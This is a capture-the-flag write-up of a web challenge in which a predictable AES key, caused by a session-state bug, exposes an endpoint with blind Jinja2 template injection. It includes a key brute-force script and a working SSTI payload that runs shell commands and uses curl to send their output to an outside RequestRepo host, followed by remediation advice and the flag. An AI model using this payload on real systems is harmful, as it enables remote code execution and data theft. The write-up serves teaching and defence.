# Demacia Shield

| Field | Details |
| :--- | :--- |
| **Event** | FIND-IT 2026 (Qualification) |
| **Category** | Web Exploitation |
| **Vulnerability** | Weak AES-128 Key, State Desynchronization, Blind SSTI -> RCE (CWE-502, CWE-1321) |
| **Tools** | Python, requests, PyCryptodome, Burp Suite, RequestRepo |

## Overview
The web app hides its analysis endpoint behind an AES-128 scheme where the key and IV are derived from the SHA-256 hash of a secret string. Because of a state desynchronization bug in the Python backend, the hashed string is not the expected combination but `None:session_seed`. Guessing that key material lets us encrypt and submit valid requests, revealing that the analysis endpoint is vulnerable to **blind SSTI** and ultimately leads to remote code execution (RCE) to read the flag.

## Reconnaissance & Analysis
Open the main page and read the challenge description:

![Challenge description](./assets/01.png)

The page contains an input that seems to lead toward the admin area:

![Main page](./assets/02.png)

Every time an input is processed, a math challenge must be answered; answering too slowly invalidates the session. A Python script was built to solve the math automatically and dig deeper into the flow:

![App flow](./assets/03.png)

The frontend validation blocks SSTI, for example the `{}` characters. However, this is only client-side, and there are 2 other decoys to ignore:

![Frontend validation and decoys](./assets/04.png)

The JavaScript shows the system uses **AES-128**: the first 4 words (16 bytes) of a SHA-256 hash are the key, and the next 16 bytes are the IV. Further analysis reveals the Python backend has a *state desync* bug so the actual hashed material is `None:session_seed`, not the expected `answer:session_seed`:

![AES JavaScript code](./assets/05.png)

## Vulnerability Root Cause

1. **State desynchronization on the backend**: after the math answer is verified, the `answer` variable disappears from the session (becomes `None`). Since Python stringifies `None` as `"None"`, the backend unknowingly uses the string `None:session_seed` as the encryption key material. This makes the key guessable and predictable.
2. **Weak encryption design**: the key and IV are derived deterministically from the SHA-256 of a guessable string, not from a strong secret. The entire "encryption" is therefore just obfuscation.
3. **Blind SSTI on the analysis endpoint**: once the protection is bypassed, the forwarded parameter is rendered as a Jinja2 template in a blind way (no direct output), so out-of-band (OOB) extraction is needed to prove RCE.

## Exploitation

Step 1: guess the backend key material by brute-forcing combinations, then send encrypted payloads to `/api/analyze`:

```python
candidates = [
    f"{sid}:{seed}",
    f"None:{seed}",
    f"{seed}:{sid}",
    ...
]
for mat in candidates:
    digest = hashlib.sha256(mat.encode('utf-8')).digest()
    key = digest[:16]
    iv = digest[16:32]
    cipher = AES.new(key, AES.MODE_CBC, iv)
    ct = cipher.encrypt(pad(pt.encode('utf-8'), AES.block_size))
    ...
```

The script finds the correct material: the backend uses `None:session_seed`. An interactive shell is then built that encrypts every payload with that key:

![Shell successfully opened](./assets/06.png)

SSTI payloads like `{{7*7}}` execute in a blind fashion. The `config` object is blocked, so an alternative path is used:

```jinja
{{ request.application.__globals__.__builtins__.__import__('os').popen('curl -X POST -d "$(ls -la)" http://s1hwvugk.requestrepo.com').read() }}
```

The output is exfiltrated to RequestRepo (out-of-band), confirming successful RCE:

![RCE confirmed via OOB](./assets/07.png)

All that remains is locating the flag. It is not in the root directory, so `app.py` is searched for the string `findit` to dump the flag.

## Remediation

- **Fix session state**: ensure all required data persists across the request lifecycle (e.g. store `answer` in memory or re-verify at execution time); do not rely on global variables that can become `None`.
- **Use proper cryptography**: do not build custom encryption from a guessable hash. Use the framework's standard session mechanism with a random secret, and treat internal endpoints as a trust boundary instead of trusting them because they are "encrypted".
- **Strict template sanitization**: never render user input as a template. Enable built-in SSTI protections, use an allowlist of templates, and block access to exotic objects like `__globals__`/`__builtins__`.
- **Restrict egress traffic**: the analysis endpoint should not be able to make outbound requests to the internet; restrict server network access (egress firewall) to make OOB exfiltration harder.

## Flag

```text
FindITCTF{d3m4c14_sh13ld_bl1nd_sst1_pwn3d}
```
